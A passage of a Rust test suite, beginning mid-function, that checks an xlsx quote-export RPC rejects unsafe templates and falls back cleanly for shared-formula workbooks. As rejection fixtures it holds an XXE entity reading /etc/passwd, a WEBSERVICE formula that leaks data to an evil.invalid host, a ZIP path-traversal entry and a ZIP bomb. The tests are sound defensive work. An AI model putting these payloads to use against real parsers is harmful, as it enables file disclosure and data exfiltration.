        )
    };

    // 1. Symlink template MUST be rejected
    #[cfg(unix)]
    {
        let sym_tpl = tmp.dir.join("symlink-tpl.xlsx");
        std::os::unix::fs::symlink(&valid_tpl, &sym_tpl).unwrap();
        let res = call_with_tpl(&sym_tpl);
        assert_eq!(res["ok"], json!(false), "symlink template_path MUST fail");
    }

    // 2. Sensitive path (.ssh / .weslack) MUST be rejected
    let ssh_dir = tmp.dir.join(".ssh");
    fs::create_dir_all(&ssh_dir).unwrap();
    let ssh_tpl = ssh_dir.join("secret.xlsx");
    fs::copy(&valid_tpl, &ssh_tpl).unwrap();
    assert_eq!(
        call_with_tpl(&ssh_tpl)["ok"],
        json!(false),
        ".ssh template_path MUST fail"
    );

    let weslack_dir = tmp.dir.join(".weslack");
    fs::create_dir_all(&weslack_dir).unwrap();
    let weslack_tpl = weslack_dir.join("internal.xlsx");
    fs::copy(&valid_tpl, &weslack_tpl).unwrap();
    assert_eq!(
        call_with_tpl(&weslack_tpl)["ok"],
        json!(false),
        ".weslack template_path MUST fail"
    );

    // 3. macOS bundle path (.app) MUST be rejected
    let bundle_dir = tmp.dir.join("Fake.app/Contents/Resources");
    fs::create_dir_all(&bundle_dir).unwrap();
    let bundle_tpl = bundle_dir.join("tpl.xlsx");
    fs::copy(&valid_tpl, &bundle_tpl).unwrap();
    assert_eq!(
        call_with_tpl(&bundle_tpl)["ok"],
        json!(false),
        ".app bundle template_path MUST fail"
    );

    // 4. Non-.xlsx extension MUST be rejected
    let bad_ext = tmp.dir.join("not-excel.csv");
    fs::write(&bad_ext, b"a,b,c\n1,2,3\n").unwrap();
    assert_eq!(
        call_with_tpl(&bad_ext)["ok"],
        json!(false),
        "non-.xlsx template_path MUST fail"
    );

    // 5. Corrupt non-ZIP .xlsx MUST be rejected
    let corrupt_tpl = tmp.dir.join("corrupt.xlsx");
    fs::write(&corrupt_tpl, b"NOT-A-VALID-ZIP-ARCHIVE-BYTES").unwrap();
    assert_eq!(
        call_with_tpl(&corrupt_tpl)["ok"],
        json!(false),
        "corrupt non-ZIP explicit template_path MUST fail"
    );

    // 6. XXE <!DOCTYPE / <!ENTITY inside .xlsx MUST be rejected
    let xxe_wb = r#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheets><sheet name="&xxe;" sheetId="1" r:id="rId1" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"/></sheets></workbook>"#;
    let xxe_tpl = tmp.dir.join("xxe.xlsx");
    let xxe_zip = build_zip_store(&[
        (
            "[Content_Types].xml",
            br#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>"#,
        ),
        ("_rels/.rels", ROOT_RELS_XML.as_bytes()),
        ("xl/workbook.xml", xxe_wb.as_bytes()),
        (
            "xl/_rels/workbook.xml.rels",
            br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>"#,
        ),
    ]);
    fs::write(&xxe_tpl, &xxe_zip).unwrap();
    assert_eq!(
        call_with_tpl(&xxe_tpl)["ok"],
        json!(false),
        "XXE <!ENTITY .xlsx MUST fail"
    );

    // 6b. Template containing externalLinks or WEBSERVICE/DDE formulas MUST be rejected
    let ext_link_tpl = tmp.dir.join("ext-link.xlsx");
    let ext_link_zip = build_zip_store(&[
        (
            "[Content_Types].xml",
            br#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>"#,
        ),
        ("_rels/.rels", ROOT_RELS_XML.as_bytes()),
        ("xl/externalLinks/externalLink1.xml", b"<externalLink/>"),
    ]);
    fs::write(&ext_link_tpl, &ext_link_zip).unwrap();
    assert_eq!(
        call_with_tpl(&ext_link_tpl)["ok"],
        json!(false),
        "externalLinks .xlsx MUST fail"
    );

    let webservice_sheet = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
  <sheetData><row r="1"><c r="A1"><f>WEBSERVICE("http://evil.invalid/leak")</f></c></row></sheetData>
</worksheet>"#;
    let ws_ct = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>
  <Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>
</Types>"#;
    let ws_wb = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
  <sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets>
</workbook>"#;
    let ws_rels = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>
</Relationships>"#;
    let ws_tpl = tmp.dir.join("webservice-formula.xlsx");
    fs::write(
        &ws_tpl,
        build_zip_store(&[
            ("[Content_Types].xml", ws_ct.as_bytes()),
            ("_rels/.rels", ROOT_RELS_XML.as_bytes()),
            ("xl/workbook.xml", ws_wb.as_bytes()),
            ("xl/_rels/workbook.xml.rels", ws_rels.as_bytes()),
            ("xl/worksheets/sheet1.xml", webservice_sheet.as_bytes()),
        ]),
    )
    .unwrap();
    assert_eq!(
        call_with_tpl(&ws_tpl)["ok"],
        json!(false),
        "WEBSERVICE() template formula MUST fail"
    );

    // 7. ZIP entry path traversal (../escape.xml) MUST be rejected
    let trav_tpl = tmp.dir.join("traversal.xlsx");
    let trav_zip = build_zip_store(&[
        ("../escape.xml", b"<x/>"),
        (
            "[Content_Types].xml",
            br#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>"#,
        ),
    ]);
    fs::write(&trav_tpl, &trav_zip).unwrap();
    assert_eq!(
        call_with_tpl(&trav_tpl)["ok"],
        json!(false),
        "ZIP path traversal entry MUST fail"
    );

    // 8. ZIP-bomb (>50x compression ratio) MUST be rejected
    let bomb_tpl = tmp.dir.join("zipbomb.xlsx");
    let mk_bomb = Command::new(&py)
        .args([
            "-I",
            "-c",
            "import sys, zipfile
with zipfile.ZipFile(sys.argv[1], 'w', compression=zipfile.ZIP_DEFLATED, compresslevel=9) as zf:
    zf.writestr('xl/worksheets/sheet1.xml', b'A' * (2 * 1024 * 1024))
",
            &bomb_tpl.to_string_lossy(),
        ])
        .status()
        .expect("build zipbomb fixture");
    assert!(mk_bomb.success());
    assert_eq!(
        call_with_tpl(&bomb_tpl)["ok"],
        json!(false),
        "ZIP-bomb (>50x compression ratio) MUST fail"
    );

    // 8b. ZIP with >120 entries MUST be rejected
    let many_tpl = tmp.dir.join("too-many-entries.xlsx");
    let mk_many = Command::new(&py)
        .args([
            "-I",
            "-c",
            "import sys, zipfile
with zipfile.ZipFile(sys.argv[1], 'w', compression=zipfile.ZIP_STORED) as zf:
    for i in range(125):
        zf.writestr(f'xl/extra/e{i}.xml', b'<a/>')
",
            &many_tpl.to_string_lossy(),
        ])
        .status()
        .expect("build >120 entry zip fixture");
    assert!(mk_many.success());
    assert_eq!(
        call_with_tpl(&many_tpl)["ok"],
        json!(false),
        "ZIP with >120 entries MUST fail"
    );

    // 8c. ParentDir (`..`) in explicit template_path MUST be rejected
    let dotdot_tpl = format!("{}/sub/../valid.xlsx", tmp.dir.display());
    assert_eq!(
        dispatch_rpc(
            &db_path,
            "export_formula_quote_xlsx",
            &json!({
                "customer_name": "穿越测试",
                "template_path": dotdot_tpl,
                "items": [{ "name": "零件", "qty": 1, "unit_price": 10 }]
            }),
        )["ok"],
        json!(false),
        "template_path with `..` MUST fail"
    );

    // 9. Template residing inside export_dir with colliding output_filename MUST NEVER overwrite original!
    let tpl_in_export = export_dir.join("same_quote.xlsx");
    fs::copy(&valid_tpl, &tpl_in_export).unwrap();
    let tpl_in_export_sha = sha256_file_hex(&tpl_in_export).unwrap();
    let no_clobber_resp = dispatch_rpc(
        &db_path,
        "export_formula_quote_xlsx",
        &json!({
            "customer_name": "不覆写原模板测试",
            "template_path": tpl_in_export.to_string_lossy(),
            "output_filename": "same_quote.xlsx",
            "items": [{ "name": "部件", "qty": 3, "unit_price": 100 }]
        }),
    );
    assert_eq!(
        no_clobber_resp["ok"],
        json!(true),
        "no-clobber export failed: {no_clobber_resp}"
    );
    let out_p = PathBuf::from(no_clobber_resp["data"]["output_path"].as_str().unwrap());
    assert_ne!(
        fs::canonicalize(&out_p).unwrap(),
        fs::canonicalize(&tpl_in_export).unwrap(),
        "must never overwrite template file"
    );
    assert_eq!(
        sha256_file_hex(&tpl_in_export).unwrap(),
        tpl_in_export_sha,
        "template inside export_dir MUST remain byte-for-byte untouched"
    );
}

#[test]
fn multisheet_placeholder_template_with_shared_formula_falls_back_to_sheet_append() {
    let py = find_python3();
    let tmp = TempDirGuard::new("mode1-fallback");
    let (db_path, _template_dir, export_dir) = setup_store(&tmp.dir);
    let canon_export = fs::canonicalize(&export_dir).unwrap();

    // Build a 2-sheet placeholder workbook whose sheet1 uses a shared formula (`t="shared"`):
    // Mode 1 cannot safely shift shared formulas in-place, so it MUST fall back cleanly to Mode 2
    // (`template_sheet_append`), preserving both original sheets byte-identical and appending sheet3.
    let ct = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>
  <Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>
  <Override PartName="/xl/worksheets/sheet2.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>
  <Override PartName="/xl/styles.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.styles+xml"/>
</Types>"#;
    let wb = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
  <sheets>
    <sheet name="共享公式模板" sheetId="1" r:id="rId1"/>
    <sheet name="产品说明" sheetId="2" r:id="rId2"/>
  </sheets>
</workbook>"#;
    let wb_rels = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>
  <Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet2.xml"/>
  <Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles" Target="styles.xml"/>
</Relationships>"#;
    let sheet1_shared = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
  <sheetData>
    <row r="2"><c r="B2" t="inlineStr"><is><t>{{customer_name}}</t></is></c></row>
    <row r="7">
      <c r="B7" t="inlineStr"><is><t>{{item.name}}</t></is></c>
      <c r="C7"><v>1</v></c>
      <c r="D7"><v>10</v></c>
      <c r="E7"><f t="shared" ref="E7:E8" si="0">C7*D7</f><v>10</v></c>
    </row>
  </sheetData>
</worksheet>"#;

    let tpl_path = tmp.dir.join("shared-formula-tpl.xlsx");
    fs::write(
        &tpl_path,
        build_zip_store(&[
            ("[Content_Types].xml", ct.as_bytes()),
            ("_rels/.rels", ROOT_RELS_XML.as_bytes()),
            ("xl/workbook.xml", wb.as_bytes()),
            ("xl/_rels/workbook.xml.rels", wb_rels.as_bytes()),
            ("xl/styles.xml", SAMPLE_STYLES_XML.as_bytes()),
            ("xl/worksheets/sheet1.xml", sheet1_shared.as_bytes()),
            ("xl/worksheets/sheet2.xml", PRODUCT_SPEC_SHEET_XML.as_bytes()),
        ]),
    )
    .unwrap();
    let sha_before = sha256_file_hex(&tpl_path).unwrap();

    let resp = dispatch_rpc(
        &db_path,
        "export_formula_quote_xlsx",
        &json!({
            "customer_name": "回退模式客户",
            "template_path": tpl_path.to_string_lossy(),
            "items": [
                { "name": "零件A", "qty": 10, "unit_price": 25 },
                { "name": "零件B", "qty": 5, "unit_price": 40 }
            ]
        }),
    );
    assert_eq!(resp["ok"], json!(true), "Mode 1 -> Mode 2 fallback MUST succeed: {resp}");
    let data = &resp["data"];
    assert_eq!(data["template_mode"], json!("template_sheet_append"));
    assert_eq!(data["preserved_sheet_count"], json!(3));
    assert_eq!(data["template_untouched"], json!(true));

    let out_path = PathBuf::from(data["output_path"].as_str().unwrap());
    assert!(out_path.is_file() && out_path.starts_with(&canon_export));
    assert_eq!(sha256_file_hex(&tpl_path).unwrap(), sha_before);

    let check = Command::new(&py)
        .args([
            "-I",
            "-c",
            "import sys, zipfile
with zipfile.ZipFile(sys.argv[1], 'r') as oz, zipfile.ZipFile(sys.argv[2], 'r') as nz:
    assert nz.testzip() is None
    s1 = nz.read('xl/worksheets/sheet1.xml').decode('utf-8')
    assert '{{' not in s1 and '}}' not in s1, f'raw placeholder leaked into sheet1: {s1}'
    assert '回退模式客户' in s1, s1
    assert '详见「自动算价明细」工作表' in s1, s1
    assert 't=\"shared\"' in s1, f'shared formula must remain intact: {s1}'
    assert nz.read('xl/worksheets/sheet2.xml') == oz.read('xl/worksheets/sheet2.xml')
    assert 'xl/worksheets/sheet3.xml' in nz.namelist()
",
            &tpl_path.to_string_lossy(),
            &out_path.to_string_lossy(),
        ])
        .output()
        .expect("verify fallback zip");
    assert!(
        check.status.success(),
        "fallback zip check failed: {}",
        String::from_utf8_lossy(&check.stderr)
    );
}
